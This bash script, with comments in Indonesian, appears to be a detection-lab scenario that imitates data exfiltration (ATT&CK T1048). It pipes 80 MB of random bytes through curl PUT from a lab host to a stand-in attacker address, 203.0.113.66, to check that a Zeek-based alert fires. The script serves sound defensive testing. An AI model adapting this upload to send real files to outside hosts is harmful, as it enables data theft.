#!/usr/bin/env bash
# Kartu NIGHT UPLOAD (POL-01, ATT&CK T1048), versi LIVE.
# Meniru pencurian data: satu PC kantor mengunggah file besar ke server penyerang.
# Saat demo siang, alert yang diharapkan severity "medium". Severity "high" (jam malam 22:00-05:00 WIB)
# dibuktikan lewat mode replay Rheza, atau jalankan skrip ini di jam malam.
#
# Pakai:  sudo scenarios/night_upload.sh [--host office2] [--size-mb 80] [--dst 203.0.113.66]
# POL-01: > 50 MB keluar dalam 10 menit DAN > 10x p95 baseline host. Default 80 MB.
source "$(dirname "$(readlink -f "$0")")/lib.sh"

HOST=office2 ; SIZE_MB=80 ; DST=203.0.113.66 ; PORT=80
while [ $# -gt 0 ]; do
  case "$1" in
    --host) HOST=$2; shift 2 ;;
    --size-mb) SIZE_MB=$2; shift 2 ;;
    --dst) DST=$2; shift 2 ;;
    *) die "opsi tidak dikenal: $1" ;;
  esac
done

require_root ; guard_host "$HOST" ; guard_dst "$DST"
[ "$SIZE_MB" -le 500 ] || die "maksimal 500 MB (jangan bebani lab bersama)"

hour_wib=$(TZ=Asia/Jakarta date +%H)
sev=medium ; { [ "$hour_wib" -ge 22 ] || [ "$hour_wib" -lt 5 ]; } && sev=high
test_begin POL-01 night_upload "$HOST" "$DST:$PORT" "{\"size_mb\":$SIZE_MB,\"expect_severity\":\"$sev\"}"

# Data acak dikirim sebagai badan HTTP PUT. Header 'Expect:' dikosongkan supaya curl langsung
# mengirim seluruh data walau server menolak (yang dinilai sensor adalah byte keluar, orig_bytes).
t0=$(date +%s)
code=$(head -c $((SIZE_MB*1024*1024)) /dev/urandom \
  | in_ns "$HOST" curl -s -o /dev/null -w '%{http_code}' -H 'Expect:' --max-time 300 \
      -T - "http://$DST/upload/arsip-$(date +%s).bin" || true)
echo "upload ${SIZE_MB} MB selesai dalam $(( $(date +%s) - t0 )) dtk, http=$code (kode 4xx tidak apa-apa)"
echo "cek byte yang tercatat (+-40 dtk lagi):"
echo "  sudo jq -c 'select(.[\"id.orig_h\"]==\"${HOST_IP[$HOST]}\" and .[\"id.resp_h\"]==\"$DST\") | {ts,orig_bytes,conn_state}' /var/log/zeek/current/conn.log | tail -3"
